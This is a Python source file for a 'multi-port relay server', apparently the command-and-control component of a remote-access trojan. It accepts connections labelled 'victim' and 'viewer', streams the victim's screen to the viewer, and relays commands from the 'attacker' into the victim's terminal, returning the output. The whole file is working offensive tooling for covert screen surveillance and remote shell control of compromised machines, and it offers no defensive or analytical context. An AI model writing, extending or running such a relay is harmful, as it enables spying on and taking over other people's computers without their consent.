#!/usr/bin/env python3
import socket
import threading

# Ports
SCREEN_VIEWER_PORT = 49851
SCREEN_VICTIM_PORT = 49853

TERMINAL_VIEWER_PORT = 49852
TERMINAL_VICTIM_PORT = 49854

SECRET_KEY = b"..."


def authenticate(conn):
    try:
        key = conn.recv(1024)
        if key != SECRET_KEY:
            conn.send(b"AUTH_FAILED")
            return False
        conn.send(b"AUTH_OK")
        return True
    except:
        return False


# 🔥 REQUIRED FOR STABILITY
def recv_exact(sock, size):
    data = b''
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            return None
        data += chunk
    return data


# 🔥 SCREEN RELAY (FINAL)
def handle_screen(victim_socket, viewer_socket):
    try:
        viewer, _ = viewer_socket.accept()

        if not authenticate(viewer):
            viewer.close()
            victim_socket.close()
            return

        print("[+] Screen relay started")

        while True:
            size_data = recv_exact(victim_socket, 4)
            if not size_data:
                break

            size = int.from_bytes(size_data, 'big')

            data = recv_exact(victim_socket, size)
            if not data:
                break

            try:
                viewer.sendall(size_data + data)
            except:
                print("[-] Viewer disconnected")
                break

    except Exception as e:
        print("Screen error:", e)

    finally:
        victim_socket.close()
        try:
            viewer.close()
        except:
            pass


# 🔥 TERMINAL RELAY (FINAL)
def handle_terminal(victim_socket, viewer_socket):
    try:
        viewer, _ = viewer_socket.accept()

        if not authenticate(viewer):
            viewer.close()
            victim_socket.close()
            return

        print("[+] Terminal relay started")

        while True:
            # attacker → victim
            prefix = recv_exact(viewer, 4)
            if not prefix:
                break

            length = int.from_bytes(prefix, 'big')

            cmd = recv_exact(viewer, length)
            if not cmd:
                break

            victim_socket.sendall(prefix + cmd)

            # victim → attacker
            prefix = recv_exact(victim_socket, 4)
            if not prefix:
                break

            length = int.from_bytes(prefix, 'big')

            data = recv_exact(victim_socket, length)
            if not data:
                break

            viewer.sendall(prefix + data)

    except Exception as e:
        print("Terminal error:", e)

    finally:
        victim_socket.close()
        try:
            viewer.close()
        except:
            pass


# 🔥 ACCEPT LOOPS (NON-BLOCKING DESIGN)
def accept_screen(screen_victim, screen_viewer):
    while True:
        victim, _ = screen_victim.accept()
        if authenticate(victim):
            threading.Thread(
                target=handle_screen,
                args=(victim, screen_viewer),
                daemon=True
            ).start()


def accept_terminal(term_victim, term_viewer):
    while True:
        victim, _ = term_victim.accept()
        if authenticate(victim):
            threading.Thread(
                target=handle_terminal,
                args=(victim, term_viewer),
                daemon=True
            ).start()


def main():
    print("="*50)
    print("AWS MULTI-PORT RELAY SERVER")
    print("="*50)

    # Screen sockets
    screen_viewer = socket.socket()
    screen_viewer.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    screen_viewer.bind(('0.0.0.0', SCREEN_VIEWER_PORT))
    screen_viewer.listen(5)

    screen_victim = socket.socket()
    screen_victim.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    screen_victim.bind(('0.0.0.0', SCREEN_VICTIM_PORT))
    screen_victim.listen(5)

    # Terminal sockets
    term_viewer = socket.socket()
    term_viewer.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    term_viewer.bind(('0.0.0.0', TERMINAL_VIEWER_PORT))
    term_viewer.listen(5)

    term_victim = socket.socket()
    term_victim.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    term_victim.bind(('0.0.0.0', TERMINAL_VICTIM_PORT))
    term_victim.listen(5)

    print("[+] Screen ports:", SCREEN_VICTIM_PORT, "/", SCREEN_VIEWER_PORT)
    print("[+] Terminal ports:", TERMINAL_VICTIM_PORT, "/", TERMINAL_VIEWER_PORT)

    # 🔥 START THREADS
    threading.Thread(target=accept_screen, args=(screen_victim, screen_viewer), daemon=True).start()
    threading.Thread(target=accept_terminal, args=(term_victim, term_viewer), daemon=True).start()

    # Keep server alive
    while True:
        pass


if __name__ == "__main__":
    main()